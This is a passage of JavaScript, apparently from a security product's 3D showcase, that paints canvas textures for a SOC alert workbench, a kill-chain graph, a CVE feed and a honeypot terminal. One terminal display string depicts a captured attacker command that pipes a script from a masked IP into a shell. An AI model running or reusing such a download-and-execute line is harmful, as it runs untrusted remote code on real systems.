  ctx.fillRect(0, 0, 1024, 44);
  ctx.fillStyle = guardAlert ? '#d6453a' : '#2f946a';
  ctx.fillRect(0, 0, 8, 44);
  ctx.fillStyle = '#efeae0';
  ctx.font = '600 16px "IBM Plex Mono", monospace';
  ctx.fillText('AGENTIC SOC // SIEM · SOAR · UEBA INCIDENT WORKBENCH', 24, 28);
  ctx.fillStyle = guardAlert ? '#f06458' : '#c8a258';
  ctx.fillText(guardAlert ? 'GUARDRAIL: ACTION INTERCEPTED' : 'THROUGHPUT: 200 CRIT EPS · 5 AGENTS', 640, 28);

  // Left Pane: Live SIEM Alert Queue (x: 16..556)
  ctx.fillStyle = '#101114';
  ctx.fillRect(16, 58, 540, 438);
  ctx.strokeStyle = 'rgba(239,234,224,0.12)';
  ctx.strokeRect(16, 58, 540, 438);

  ctx.fillStyle = '#9a968e';
  ctx.font = '600 13px "IBM Plex Mono", monospace';
  ctx.fillText('SEVERITY   INCIDENT / MITRE ATT&CK                  STATUS', 32, 86);
  ctx.strokeStyle = 'rgba(239,234,224,0.08)';
  ctx.beginPath(); ctx.moveTo(24, 98); ctx.lineTo(548, 98); ctx.stroke();

  const alerts = [
    { sev: 'CRIT', col: '#d6453a', txt: 'T1558.003 Kerberoast · DC-PROD-02', st: 'RCA DONE' },
    { sev: 'CRIT', col: '#d6453a', txt: 'T1021.002 SMB Lateral · 10.14.8.21', st: guardAlert ? 'BLOCKED' : 'CONTAINED' },
    { sev: 'HIGH', col: '#c8a258', txt: 'T1059.001 Encoded PS · FIN-WKS-19', st: 'TRIAGED' },
    { sev: 'HIGH', col: '#c8a258', txt: 'T1078 Impossible Travel · svc_etl', st: 'CORRELATED' },
    { sev: 'MED ', col: '#8d8b84', txt: 'T1046 Internal Port Sweep · DMZ-04', st: 'SUPPRESSED' },
    { sev: 'HIGH', col: '#c8a258', txt: 'T1003 LSASS Handle · APP-NODE-07', st: 'SOAR READY' },
    { sev: 'LOW ', col: '#5a5c62', txt: 'UEBA Baseline Drift · VPN-GW-01', st: 'CLOSED FP' },
  ];

  alerts.forEach((a, i) => {
    const y = 112 + i * 52;
    ctx.fillStyle = i === 1 && guardAlert ? 'rgba(214,69,58,0.16)' : i === 0 ? 'rgba(200,162,88,0.09)' : 'rgba(255,255,255,0.018)';
    ctx.fillRect(24, y, 524, 42);
    ctx.fillStyle = a.col;
    ctx.fillRect(24, y, 4, 42);
    ctx.font = '600 14px "IBM Plex Mono", monospace';
    ctx.fillText(a.sev, 38, y + 26);
    ctx.fillStyle = '#e8e3d9';
    ctx.font = '400 14px "IBM Plex Mono", monospace';
    ctx.fillText(a.txt, 100, y + 26);
    ctx.fillStyle = a.st === 'BLOCKED' ? '#f06458' : a.st === 'CONTAINED' || a.st === 'RCA DONE' ? '#38a173' : '#c8a258';
    ctx.font = '600 13px "IBM Plex Mono", monospace';
    ctx.fillText(a.st, 456, y + 26);
  });

  // Right Pane: Autonomous Agent CoT Investigation & SOAR Action (x: 572..1008)
  ctx.fillStyle = '#101114';
  ctx.fillRect(572, 58, 436, 438);
  ctx.strokeStyle = guardAlert ? 'rgba(214,69,58,0.5)' : 'rgba(200,162,88,0.34)';
  ctx.strokeRect(572, 58, 436, 438);

  ctx.fillStyle = '#c8a258';
  ctx.font = '600 14px "IBM Plex Mono", monospace';
  ctx.fillText('AGENTIC RCA TRACE // 20B SECURITY MODEL', 590, 86);

  const steps = [
    ['[01] CORRELATOR AGENT', 'Linked 14 Sysmon + Kerberos logs (40k SOP CoT)', '#38a173'],
    ['[02] GRAPH MEMORY LOOKUP', 'Episodic: prior host alert 6d ago · Procedural: SOP-44', '#c8a258'],
    ['[03] ROOT CAUSE VERDICT', 'Compromised svc token pivoting via SMB ADMIN$', '#efeae0'],
    ['[04] VALIDATION HARNESS', guardAlert ? 'REJECTED unverified FW drop on DC-PROD-02!' : 'CMDB asset check PASS · Blast-radius check PASS', guardAlert ? '#f06458' : '#38a173'],
    ['[05] SOAR DISPATCH', guardAlert ? 'HALTED → Escalated to Tier-2 Human Analyst' : 'Isolated 10.14.8.21 · Revoked Kerberos TGT', guardAlert ? '#f06458' : '#38a173'],
  ];

  steps.forEach((s, i) => {
    const y = 108 + i * 74;
    ctx.fillStyle = 'rgba(255,255,255,0.025)';
    ctx.fillRect(588, y, 404, 62);
    ctx.fillStyle = s[2];
    ctx.fillRect(588, y, 4, 62);
    ctx.font = '600 13px "IBM Plex Mono", monospace';
    ctx.fillText(s[0], 604, y + 22);
    ctx.fillStyle = '#c8c3b8';
    ctx.font = '400 12.5px "IBM Plex Mono", monospace';
    ctx.fillText(s[1], 604, y + 46);
  });

  const tex = toTexture(canvas, { repeat: [1, 1], srgb: true });
  tex.wrapS = THREE.ClampToEdgeWrapping;
  tex.wrapT = THREE.ClampToEdgeWrapping;
  cache.set(key, tex);
  return tex;
}


/**
 * REAL-WORLD SIEM LEFT SIDE MONITOR: 4-LAYER GRAPH MEMORY & KILL-CHAIN ENTITY GRAPH
 */
export function getSiemGraphScreenTexture() {
  if (cache.has('siemGraph')) return cache.get('siemGraph');
  const [canvas, ctx] = makeCanvas(512, 640);

  ctx.fillStyle = '#0a0a0c';
  ctx.fillRect(0, 0, 512, 640);
  ctx.strokeStyle = 'rgba(200,162,88,0.35)';
  ctx.lineWidth = 2;
  ctx.strokeRect(10, 10, 492, 620);

  ctx.fillStyle = '#151518';
  ctx.fillRect(12, 12, 488, 42);
  ctx.fillStyle = '#c8a258';
  ctx.font = '600 15px "IBM Plex Mono", monospace';
  ctx.fillText('GRAPH MEMORY // 4-LAYER KILL CHAIN', 26, 38);

  // Subtle graph background grid
  ctx.strokeStyle = 'rgba(255,255,255,0.04)';
  ctx.lineWidth = 1;
  for (let i = 64; i < 480; i += 48) {
    ctx.beginPath(); ctx.moveTo(i, 64); ctx.lineTo(i, 440); ctx.stroke();
  }
  for (let j = 80; j < 440; j += 48) {
    ctx.beginPath(); ctx.moveTo(24, j); ctx.lineTo(488, j); ctx.stroke();
  }

  // Entity Kill-Chain Graph Nodes
  const nodes = [
    { x: 110, y: 125, r: 22, col: '#d6453a', lbl: 'EXT C2' },
    { x: 256, y: 185, r: 24, col: '#c8a258', lbl: 'WKS-19' },
    { x: 392, y: 140, r: 20, col: '#b8b3a8', lbl: 'svc_etl' },
    { x: 185, y: 300, r: 22, col: '#c8a258', lbl: 'SMB 445' },
    { x: 356, y: 315, r: 26, col: '#d6453a', lbl: 'DC-02' },
    { x: 256, y: 395, r: 20, col: '#38a173', lbl: 'SOP-44' },
  ];
  const edges = [[0, 1], [1, 2], [1, 3], [3, 4], [2, 4], [4, 5], [3, 5]];

  ctx.strokeStyle = 'rgba(200,162,88,0.52)';
  ctx.lineWidth = 2;
  edges.forEach(([a, b]) => {
    ctx.beginPath();
    ctx.moveTo(nodes[a].x, nodes[a].y);
    ctx.lineTo(nodes[b].x, nodes[b].y);
    ctx.stroke();
  });

  nodes.forEach((n) => {
    ctx.beginPath();
    ctx.arc(n.x, n.y, n.r, 0, Math.PI * 2);
    ctx.fillStyle = '#121316';
    ctx.fill();
    ctx.strokeStyle = n.col;
    ctx.lineWidth = 3;
    ctx.stroke();
    ctx.fillStyle = '#efeae0';
    ctx.font = '600 12px "IBM Plex Mono", monospace';
    ctx.textAlign = 'center';
    ctx.fillText(n.lbl, n.x, n.y + 4);
  });
  ctx.textAlign = 'left';

  // Bottom 4 Memory Layer Status Cards
  const layers = [
    ['EPISODIC', '14,820 past incident chains indexed'],
    ['PROCEDURAL', '40,000 analyst SOP CoT trajectories'],
    ['SEMANTIC', 'ATT&CK v17 + CVE/CPE ontology'],
    ['TEMPORAL', 'Sub-second event causality window'],
  ];
  layers.forEach((l, i) => {
    const y = 456 + i * 40;
    ctx.fillStyle = 'rgba(255,255,255,0.03)';
    ctx.fillRect(24, y, 464, 32);
    ctx.fillStyle = '#c8a258';
    ctx.font = '600 13px "IBM Plex Mono", monospace';
    ctx.fillText(l[0], 36, y + 21);
    ctx.fillStyle = '#b4afa4';
    ctx.font = '400 12.5px "IBM Plex Mono", monospace';
    ctx.fillText(l[1], 148, y + 21);
  });

  const tex = toTexture(canvas, { repeat: [1, 1], srgb: true });
  tex.wrapS = THREE.ClampToEdgeWrapping;
  tex.wrapT = THREE.ClampToEdgeWrapping;
  cache.set('siemGraph', tex);
  return tex;
}

/**
 * REAL-WORLD SIEM RIGHT SIDE MONITOR: DETERMINISTIC VALIDATION HARNESS
 */
export function getSiemGuardScreenTexture(guardAlert = false) {
  const key = `siemGuard:${guardAlert ? 1 : 0}`;
  if (cache.has(key)) return cache.get(key);
  const [canvas, ctx] = makeCanvas(512, 640);

  ctx.fillStyle = '#0a0a0c';
  ctx.fillRect(0, 0, 512, 640);
  ctx.strokeStyle = guardAlert ? 'rgba(214,69,58,0.65)' : 'rgba(56,161,115,0.45)';
  ctx.lineWidth = 2;
  ctx.strokeRect(10, 10, 492, 620);

  ctx.fillStyle = '#151518';
  ctx.fillRect(12, 12, 488, 42);
  ctx.fillStyle = guardAlert ? '#f06458' : '#38a173';
  ctx.font = '600 15px "IBM Plex Mono", monospace';
  ctx.fillText('VALIDATION HARNESS // ZERO HALLUCINATION', 24, 38);

  const checks = [
    ['SCHEMA & ARG CHECK', 'PASS', '#38a173', 'Strict JSON action contract verified'],
    ['CMDB ASSET EXISTENCE', 'PASS', '#38a173', 'Host 10.14.8.21 confirmed active'],
    ['POLICY BLAST RADIUS', guardAlert ? 'DENY' : 'PASS', guardAlert ? '#f06458' : '#38a173', guardAlert ? 'Domain Controller auto-block prohibited' : 'Single workstation quarantine allowed'],
    ['EVIDENCE GROUNDING', guardAlert ? 'FAIL' : 'PASS', guardAlert ? '#f06458' : '#38a173', guardAlert ? 'Unverified IOC hash rejected by loop' : 'All 14 log IDs cited in trace'],
    ['SOAR EXECUTION GATE', guardAlert ? 'HOLD' : 'EXEC', guardAlert ? '#c8a258' : '#38a173', guardAlert ? 'Routed to SOC analyst approval queue' : 'Dispatched via SOAR API in 38ms'],
  ];

  checks.forEach((c, i) => {
    const y = 74 + i * 96;
    ctx.fillStyle = c[1] === 'DENY' || c[1] === 'FAIL' ? 'rgba(214,69,58,0.14)' : 'rgba(255,255,255,0.025)';
    ctx.fillRect(24, y, 464, 80);
    ctx.fillStyle = c[2];
    ctx.fillRect(24, y, 5, 80);
    ctx.font = '600 14px "IBM Plex Mono", monospace';
    ctx.fillStyle = '#efeae0';
    ctx.fillText(c[0], 42, y + 28);
    ctx.fillStyle = c[2];
    ctx.fillText(`[ ${c[1]} ]`, 392, y + 28);
    ctx.fillStyle = '#a8a398';
    ctx.font = '400 13px "IBM Plex Mono", monospace';
    ctx.fillText(c[3], 42, y + 58);
  });

  // Model cluster footer
  ctx.fillStyle = '#141417';
  ctx.fillRect(24, 560, 464, 54);
  ctx.fillStyle = '#c8a258';
  ctx.font = '600 13px "IBM Plex Mono", monospace';
  ctx.fillText('CUSTOM SECURITY MODELS: 3B · 7B · 20B', 42, 584);
  ctx.fillStyle = '#9a968e';
  ctx.font = '400 12px "IBM Plex Mono", monospace';
  ctx.fillText('B300 / A100 CLUSTER · CUSTOM TOKENIZER · SFT + RL', 42, 604);

  const tex = toTexture(canvas, { repeat: [1, 1], srgb: true });
  tex.wrapS = THREE.ClampToEdgeWrapping;
  tex.wrapT = THREE.ClampToEdgeWrapping;
  cache.set(key, tex);
  return tex;
}


/**
 * Load real VulnSocial UI screenshot onto a CanvasTexture with dark matte-obsidian bezel
 */
export function getVulnSocialScreenTexture() {
  if (cache.has('vulnsocialScreen')) return cache.get('vulnsocialScreen');

  const [canvas, ctx] = makeCanvas(1024, 512);

  const paintFallback = () => {
    ctx.fillStyle = '#0b0b0d';
    ctx.fillRect(0, 0, 1024, 512);
    ctx.strokeStyle = 'rgba(200,162,88,0.4)';
    ctx.lineWidth = 2;
    ctx.strokeRect(10, 10, 1004, 492);
    ctx.fillStyle = '#c8a258';
    ctx.font = '600 18px "IBM Plex Mono", monospace';
    ctx.fillText('LIVE ATTENTION FEED // VULNSOCIAL.COM', 34, 48);
    ctx.fillStyle = '#efeae0';
    ctx.font = '700 32px "Plus Jakarta Sans", sans-serif';
    ctx.fillText('What to fix first. Ranked by PoC & exploit momentum', 34, 96);

    const rows = [
      ['#01', 'CVE-2026-109618', 'CRITICAL 9.8', '3,253 signals · EXPLOIT', '#d6453a'],
      ['#02', 'CVE-2024-27834', 'MEDIUM 5.5', '86 signals · ACTIVE PoC', '#c8a258'],
      ['#03', 'CVE-2026-107441', 'HIGH 8.8', '101 signals · CISA KEV', '#d6453a'],
      ['#04', 'CVE-2026-109518', 'UNRATED', '157 signals · DISCLOSURE', '#b4afa4'],
      ['#05', 'CVE-2026-104935', 'HIGH 8.6', '93 signals · PATCH', '#38a173'],
    ];
    rows.forEach((r, idx) => {
      const y = 148 + idx * 66;
      ctx.fillStyle = 'rgba(255,255,255,0.03)';
      ctx.fillRect(34, y, 956, 52);
      ctx.fillStyle = r[4];
      ctx.fillRect(34, y, 5, 52);
      ctx.font = '600 20px "IBM Plex Mono", monospace';
      ctx.fillStyle = '#8b877e';
      ctx.fillText(r[0], 56, y + 32);
      ctx.fillStyle = '#efeae0';
      ctx.fillText(r[1], 130, y + 32);
      ctx.fillStyle = r[4];
      ctx.fillText(r[2], 420, y + 32);
      ctx.fillStyle = '#b4afa4';
      ctx.fillText(r[3], 640, y + 32);
    });
  };

  paintFallback();
  const tex = toTexture(canvas, { repeat: [1, 1], srgb: true });
  tex.wrapS = THREE.ClampToEdgeWrapping;
  tex.wrapT = THREE.ClampToEdgeWrapping;

  const img = new Image();
  img.crossOrigin = 'anonymous';
  img.onload = () => {
    ctx.fillStyle = '#09090b';
    ctx.fillRect(0, 0, 1024, 512);
    ctx.fillStyle = '#121215';
    ctx.fillRect(0, 0, 1024, 42);
    ctx.fillStyle = '#c8a258';
    ctx.font = '500 16px "IBM Plex Mono", monospace';
    ctx.fillText('VULNSOCIAL.COM // 49,000+ CVEs · 164,000+ OSINT SIGNALS · 100K+ VIEWS', 24, 26);

    const ratio = img.width / img.height;
    const drawW = 1004;
    const drawH = Math.min(350, drawW / ratio);
    ctx.drawImage(img, 10, 52, drawW, drawH);

    ctx.fillStyle = '#111114';
    ctx.fillRect(10, 412, 1004, 88);
    ctx.strokeStyle = 'rgba(200,162,88,0.34)';
    ctx.strokeRect(10, 412, 1004, 88);
    ctx.fillStyle = '#c8a258';
    ctx.font = '600 17px "IBM Plex Mono", monospace';
    ctx.fillText('LEAD TIME: 7–30 DAYS BEFORE CISA KEV  |  DISCLOSURE · EXPLOIT · PoC · PATCH', 30, 462);
    tex.needsUpdate = true;
  };
  img.src = 'assets/img/vulnsocial.webp';

  cache.set('vulnsocialScreen', tex);
  return tex;
}

/**
 * Machined Hexagonal Brass Faraday Containment Mesh (Architectural Honeypot Cage)
 */
export function getHexMeshTexture(repeat = [6, 3]) {
  const key = `hexMesh:${repeat.join(',')}`;
  if (cache.has(key)) return cache.get(key);

  const size = 256;
  const [canvas, ctx] = makeCanvas(size, size);
  ctx.clearRect(0, 0, size, size);

  const r = 20;
  const dx = r * 1.5;
  const dy = r * Math.sqrt(3);

  ctx.strokeStyle = 'rgba(154, 114, 40, 0.85)';
  ctx.lineWidth = 2.6;

  for (let col = -1; col < size / dx + 2; col++) {
    for (let row = -1; row < size / dy + 2; row++) {
      const cx = col * dx;
      const cy = row * dy + (col % 2 === 0 ? 0 : dy / 2);
      ctx.beginPath();
      for (let s = 0; s < 6; s++) {
        const a = (Math.PI / 3) * s;
        const x = cx + Math.cos(a) * (r - 1.5);
        const y = cy + Math.sin(a) * (r - 1.5);
        if (s === 0) ctx.moveTo(x, y);
        else ctx.lineTo(x, y);
      }
      ctx.closePath();
      ctx.stroke();
    }
  }

  const tex = toTexture(canvas, { repeat, srgb: true });
  cache.set(key, tex);
  return tex;
}

/**
 * WIREOWNED HONEYPOT LIVE ATTACKER TRAP TERMINAL (with subtle Mr. Robot CS30 tribute)
 */
export function getWireOwnedTerminalTexture(captured = false) {
  const key = `wireTerm:${captured ? 1 : 0}`;
  if (cache.has(key)) return cache.get(key);

  const [canvas, ctx] = makeCanvas(1024, 440);
  ctx.fillStyle = '#09090b';
  ctx.fillRect(0, 0, 1024, 440);

  // Header bar
  ctx.fillStyle = '#141417';
  ctx.fillRect(0, 0, 1024, 44);
  ctx.fillStyle = captured ? '#c9372c' : '#c8a258';
  ctx.fillRect(0, 0, 8, 44);
  ctx.fillStyle = '#efeae0';
  ctx.font = '600 17px "IBM Plex Mono", monospace';
  ctx.fillText('WIREOWNED // GLOBAL DECOY: CS30-GW-01  ["control is an illusion"]', 24, 28);
  ctx.fillStyle = captured ? '#f06458' : '#38a173';
  ctx.fillText(captured ? 'WORM CUSTODY: LOCKED' : 'NMAP LABEL: NONE', 775, 28);

  // Terminal border
  ctx.strokeStyle = captured ? 'rgba(201,55,44,0.48)' : 'rgba(200,162,88,0.34)';
  ctx.lineWidth = 2;
  ctx.strokeRect(12, 54, 1000, 374);

  const lines = captured
    ? [
        ['#8e8a82', 'root@cs30-gw-01:~# curl -s http://185.x.x.9/fsoc_rondodox.sh | sh'],
        ['#c8a258', '[ENCODER]   Wire frame written in code (seq=4412, cred=128) · 0 model framing'],
        ['#38a173', '[PASS 1]    First-stage dropper stored by SHA-256 (10,616 B · NEVER EXECUTED)'],
        ['#c8a258', '[PASS 2]    Recursive fetch extracted 18 links -> 8 ELF implants captured (28.7s)'],
        ['#f06458', '[ALERT]     RondoDox x86/ARM + JOMANGY PBX pack · 20% UNSEEN BY VT / OTX'],
        ['#f06458', '[INTEL]     Flagged 2 WEEKS BEFORE PUBLIC REPORTING across 7 strategic sites'],
        ['#efeae0', '[DIODE]     One-way transfer -> off-host write-only WORM collector verified'],
        ['#38a173', '[ECONOMICS] Production decoy fleet replaced: $300k -> $5k ($1M+ saved)'],
      ]
    : [
        ['#c8a258', '[HTTP  443] US-EAST  -> 200 OK Rendered HTML Admin Portal (LLM Persona)'],
        ['#38a173', '[SSH    22] EU-EAST  -> OpenSSH 8.9p1 Ubuntu shell  (root@cs30-gw-01:~#)'],
        ['#c8a258', '[SMB   445] AP-EAST  -> SMB 3.1.1 Binary File Share (code-owned frames)'],
        ['#efeae0', '[RDP  3389] SA-EAST  -> Win2022 CredSSP NLA Login   (9-stage handshake)'],
        ['#8e8a82', '[MYSQL/MQTT] EU-WEST / AP-SOUTH -> Live SQL tables + SCADA topic telemetry'],
        ['#38a173', '[FINGERPRINT] Real Linux & Windows OS mimic · Honeypot label: NONE (0/14)'],
        ['#c8a258', '[AUDITED STORE] 96.3% replies served locally (5.7M reqs) · 3.7% Qwen3.5-27B'],
        ['#efeae0', '[SETUP = PROMPT] Zero VM images to maintain · $300k -> $5k ($1M+ saved)'],
      ];

  lines.forEach((l, i) => {
    const y = 96 + i * 42;
    ctx.fillStyle = l[0];
    ctx.font = (i === 4 || i === 5) ? '600 15.5px "IBM Plex Mono", monospace' : '400 15px "IBM Plex Mono", monospace';
    ctx.fillText(l[1], 30, y);
  });

  const tex = toTexture(canvas, { repeat: [1, 1], srgb: true });
  tex.wrapS = THREE.ClampToEdgeWrapping;
  tex.wrapT = THREE.ClampToEdgeWrapping;
  cache.set(key, tex);
  return tex;
}


/**
 * HIGH-DETAIL ARCHITECTURAL RELIEF WORLD MAP (2048x1024 Color + Bump + Roughness)
 * Centered at 15°E so attacks sweep symmetrically from Americas, Europe, Asia & Oceania.
 * Satin obsidian ocean, engraved warm bronze graticule, tactile raised metallic continents.
 * Zero AI blue.
 */
export function getWorldMapTextures() {
  const key = 'worldMapPBR:v1';
  if (cache.has(key)) return cache.get(key);

  const W = 2048;
  const H = 1024;
  const [cCan, cCtx] = makeCanvas(W, H);
  const [bCan, bCtx] = makeCanvas(W, H);
  const [rCan, rCtx] = makeCanvas(W, H);

  // Equirectangular projection centered at lon0 = 15°E, lat ∈ [-58°, +76°]
  const lon0 = 15;
  const proj = (lon, lat) => {
    let dl = lon - lon0;
    while (dl > 180) dl -= 360;
    while (dl < -180) dl += 360;
    const x = ((dl + 180) / 360) * W;
    const y = ((76 - lat) / (76 - -58)) * H;
    return [x, y];
  };

  // Base ocean fill
  const oceanGrad = cCtx.createRadialGradient(W * 0.56, H * 0.42, 60, W * 0.5, H * 0.5, W * 0.62);
  oceanGrad.addColorStop(0, '#1c1d22');
  oceanGrad.addColorStop(0.55, '#15161a');
  oceanGrad.addColorStop(1, '#101114');
  cCtx.fillStyle = oceanGrad;
  cCtx.fillRect(0, 0, W, H);

  bCtx.fillStyle = '#181818';
  bCtx.fillRect(0, 0, W, H);

  rCtx.fillStyle = '#dcdcdc';
  rCtx.fillRect(0, 0, W, H);

  // Precision graticule grid (every 15° lon, 15° lat)
  cCtx.strokeStyle = 'rgba(200, 162, 88, 0.12)';
  cCtx.lineWidth = 1;
  for (let lon = -165; lon <= 195; lon += 15) {
    const [x] = proj(lon, 0);
    cCtx.beginPath();
    cCtx.moveTo(x, 0);
    cCtx.lineTo(x, H);
    cCtx.stroke();
  }
  for (let lat = -45; lat <= 75; lat += 15) {
    const [, y] = proj(15, lat);
    cCtx.strokeStyle = lat === 0 ? 'rgba(200, 162, 88, 0.28)' : 'rgba(200, 162, 88, 0.12)';
    cCtx.setLineDash(lat === 0 ? [8, 6] : []);
    cCtx.beginPath();
    cCtx.moveTo(0, y);
    cCtx.lineTo(W, y);
    cCtx.stroke();
  }
  cCtx.setLineDash([]);

  // Accurate detailed geographic continent polygons [lon, lat]
  const LANDS = [
    // North America & Central America
    [
      [-164, 66], [-156, 71], [-140, 70], [-124, 70], [-108, 68], [-94, 69], [-80, 64],
      [-78, 55], [-66, 60], [-56, 52], [-64, 44], [-71, 41], [-76, 35], [-81, 25],
      [-83, 30], [-90, 29], [-97, 26], [-96, 19], [-88, 21], [-83, 15], [-82, 9],
      [-78, 8], [-84, 10], [-92, 14], [-105, 20], [-110, 24], [-115, 31], [-121, 35],
      [-125, 43], [-124, 49], [-136, 57], [-150, 60], [-162, 56], [-166, 61],
    ],
    // Greenland
    [
      [-52, 60], [-42, 60], [-30, 68], [-20, 75], [-34, 76], [-56, 76], [-62, 71], [-54, 66],
    ],
    // Cuba / Caribbean
    [[-85, 22], [-75, 20], [-76, 22], [-84, 23]],
    // South America
    [
      [-78, 9], [-72, 12], [-62, 10], [-52, 5], [-48, 0], [-35, -6], [-35, -10],
      [-39, -18], [-42, -23], [-52, -33], [-58, -38], [-65, -43], [-68, -54],
      [-74, -52], [-73, -40], [-71, -30], [-71, -18], [-81, -5], [-80, 2],
    ],
    // Europe (Mainland + Iberia + Italy + Greece)
    [
      [-9, 37], [-9, 43], [-2, 43], [-4, 48], [2, 51], [8, 54], [10, 57],
      [14, 54], [20, 55], [24, 57], [29, 60], [22, 61], [21, 65], [14, 68],
      [26, 71], [40, 68], [58, 70], [60, 55], [48, 46], [39, 45], [30, 46],
      [28, 41], [23, 37], [19, 40], [16, 44], [13, 45], [16, 40], [12, 42],
      [8, 44], [3, 42], [-2, 36], [-6, 36],
    ],
    // UK & Ireland
    [[-6, 50], [2, 51], [1, 55], [-2, 58], [-6, 57], [-5, 53]],
    [[-10, 52], [-6, 52], [-6, 55], [-10, 54]],
    // Iceland
    [[-24, 64], [-14, 64], [-15, 66], [-23, 66]],
    // Africa
    [
      [-17, 15], [-13, 28], [-6, 36], [10, 37], [11, 33], [24, 32], [33, 31],
      [38, 22], [43, 12], [51, 12], [49, 4], [41, -2], [40, -14], [35, -24],
      [28, -33], [18, -34], [14, -22], [12, -12], [9, -2], [9, 4], [2, 6],
      [-8, 5], [-15, 11],
    ],
    // Madagascar
    [[44, -25], [47, -25], [50, -13], [48, -13], [44, -20]],
    // Asia (Arabian Peninsula + Middle East + India + Russia + China + SE Asia)
    [
      [27, 40], [36, 42], [42, 42], [49, 45], [58, 55], [60, 70], [74, 73],
      [104, 76], [136, 73], [174, 67], [178, 62], [162, 56], [156, 51], [142, 55],
      [135, 44], [128, 35], [126, 38], [121, 39], [122, 31], [120, 24], [110, 20],
      [108, 12], [104, 10], [101, 13], [103, 2], [99, 7], [96, 16], [91, 22],
      [86, 20], [80, 10], [77, 8], [73, 18], [68, 24], [61, 25], [56, 26],
      [59, 22], [52, 16], [44, 13], [40, 20], [35, 29], [35, 36], [28, 37],
    ],
    // Japan
    [[130, 32], [136, 34], [141, 36], [142, 41], [145, 44], [141, 45], [139, 39], [133, 35]],
    // Philippines
    [[120, 18], [123, 14], [126, 7], [122, 7], [120, 14]],
    // Sumatra / Java / Borneo / Sulawesi (Indonesia)
    [[96, 5], [105, -6], [115, -8], [114, -7], [104, -5], [98, 2]],
    [[109, 2], [118, 6], [118, -3], [111, -3]],
    // New Guinea
    [[131, -2], [141, -3], [150, -10], [144, -9], [135, -5]],
    // Australia
    [
      [114, -22], [122, -17], [131, -12], [137, -15], [142, -11], [146, -18],
      [153, -27], [150, -37], [141, -38], [135, -35], [128, -32], [115, -34], [113, -27],
    ],
    // New Zealand
    [[172, -35], [178, -38], [174, -42], [167, -46], [170, -41]],
  ];

  const tracePoly = (ctx, pts) => {
    ctx.beginPath();
    pts.forEach(([lon, lat], i) => {
      const [x, y] = proj(lon, lat);
      if (i === 0) ctx.moveTo(x, y);
      else ctx.lineTo(x, y);
    });
    ctx.closePath();
  };

  // Soft coastal bathymetry halo on ocean
  LANDS.forEach((poly) => {
    tracePoly(cCtx, poly);
    cCtx.strokeStyle = 'rgba(200, 162, 88, 0.16)';
    cCtx.lineWidth = 10;
    cCtx.lineJoin = 'round';
    cCtx.stroke();
  });

  // Draw raised sculpted continents on Color, Bump, and Roughness maps
  LANDS.forEach((poly) => {
    // Color fill (machined warm graphite-titanium with crisp contrast over dark ocean)
    tracePoly(cCtx, poly);
    cCtx.fillStyle = '#313238';
    cCtx.fill();

    // Subtle interior topographic texture clipped to landmass
    cCtx.save();
    cCtx.clip();
    cCtx.strokeStyle = 'rgba(200, 162, 88, 0.08)';
    cCtx.lineWidth = 1;
    for (let hy = 0; hy < H; hy += 12) {
      cCtx.beginPath();
      cCtx.moveTo(0, hy);
      cCtx.lineTo(W, hy);
      cCtx.stroke();
    }
    cCtx.restore();

    // Crisp antique bronze coastline contour
    tracePoly(cCtx, poly);
    cCtx.strokeStyle = '#c8a258';
    cCtx.lineWidth = 2.4;
    cCtx.lineJoin = 'round';
    cCtx.stroke();

    // Bump height (raised metallic slab + sharp edge ridge)
    tracePoly(bCtx, poly);
    bCtx.fillStyle = '#cfcfcf';
    bCtx.fill();
    bCtx.strokeStyle = '#ffffff';
    bCtx.lineWidth = 4;
    bCtx.stroke();

    // Roughness (shinier brushed metal sheen on continents vs matte ocean)
    tracePoly(rCtx, poly);
    rCtx.fillStyle = '#585858';
    rCtx.fill();
  });

  // Precision etched hub range rings centered on the WireOwned Core (46°E, 25°N)
  const [hx, hy] = proj(46, 25);
  [44, 96, 160].forEach((r, idx) => {
    cCtx.strokeStyle = idx === 0 ? 'rgba(56, 161, 115, 0.55)' : 'rgba(200, 162, 88, 0.26)';
    cCtx.lineWidth = idx === 0 ? 2 : 1.3;
    cCtx.setLineDash(idx === 2 ? [6, 6] : []);
    cCtx.beginPath();
    cCtx.arc(hx, hy, r, 0, Math.PI * 2);
    cCtx.stroke();
  });
  cCtx.setLineDash([]);

  // Cartographic border frame & coordinate markings
  cCtx.strokeStyle = 'rgba(200, 162, 88, 0.45)';
  cCtx.lineWidth = 3;
  cCtx.strokeRect(18, 18, W - 36, H - 36);
  cCtx.fillStyle = 'rgba(200, 162, 88, 0.65)';
  cCtx.font = '500 18px "IBM Plex Mono", monospace';
  cCtx.fillText('GLOBAL ATTACK TELEMETRY // WIREOWNED 8-PROTOCOL LLM RESPONDER', 36, H - 32);
  cCtx.fillText('7 STRATEGIC SITES · 5.7M REQUESTS · 96.3% LOCAL / 3.7% LLM', W - 650, H - 32);

  const map = toTexture(cCan, { repeat: [1, 1], srgb: true });
  map.wrapS = THREE.ClampToEdgeWrapping;
  map.wrapT = THREE.ClampToEdgeWrapping;
  const bumpMap = toTexture(bCan, { repeat: [1, 1], srgb: false });
  bumpMap.wrapS = THREE.ClampToEdgeWrapping;
  bumpMap.wrapT = THREE.ClampToEdgeWrapping;
  const roughnessMap = toTexture(rCan, { repeat: [1, 1], srgb: false });
  roughnessMap.wrapS = THREE.ClampToEdgeWrapping;
  roughnessMap.wrapT = THREE.ClampToEdgeWrapping;

  const out = { map, bumpMap, roughnessMap };
  cache.set(key, out);
  return out;
}

/**
 * HIGH-DETAIL OUTGOING LLM PROTOCOL RESPONSE CARDS
 * Physically fly outward from WireOwned across the world map back to attackers:
 *   'html'  -> Actual rendered HTML web page (200 OK Corporate Admin Portal)
 *   'ssh'   -> Live OpenSSH Ubuntu terminal session
 *   'smb'   -> Binary SMB 3.1.1 file share & code-owned frame header
 *   'rdp'   -> Windows Server 2022 RDP login screen (zero blue, architectural charcoal/gold)
 *   'mysql' -> MySQL 8.0 SQL table reply
 *   'mqtt'  -> MQTT 5.0 ICS/SCADA topic reply
 */
export function getProtocolCardTexture(kind = 'html') {
  const key = `protoCard:${kind}`;
  if (cache.has(key)) return cache.get(key);

  const W = 512;
  const H = 356;
  const [canvas, ctx] = makeCanvas(W, H);

  if (kind === 'html') {
    // ACTUAL RENDERED HTML WEB PAGE GOING OUT (Apple-crisp light web portal!)
    ctx.fillStyle = '#ffffff';
    ctx.fillRect(0, 0, W, H);

    // Browser chrome bar
    ctx.fillStyle = '#ececef';
    ctx.fillRect(0, 0, W, 44);
    // Window controls (monochrome/warm dots)
    ['#c9372c', '#c8a258', '#1d7a52'].forEach((c, i) => {
      ctx.fillStyle = c;
      ctx.beginPath();
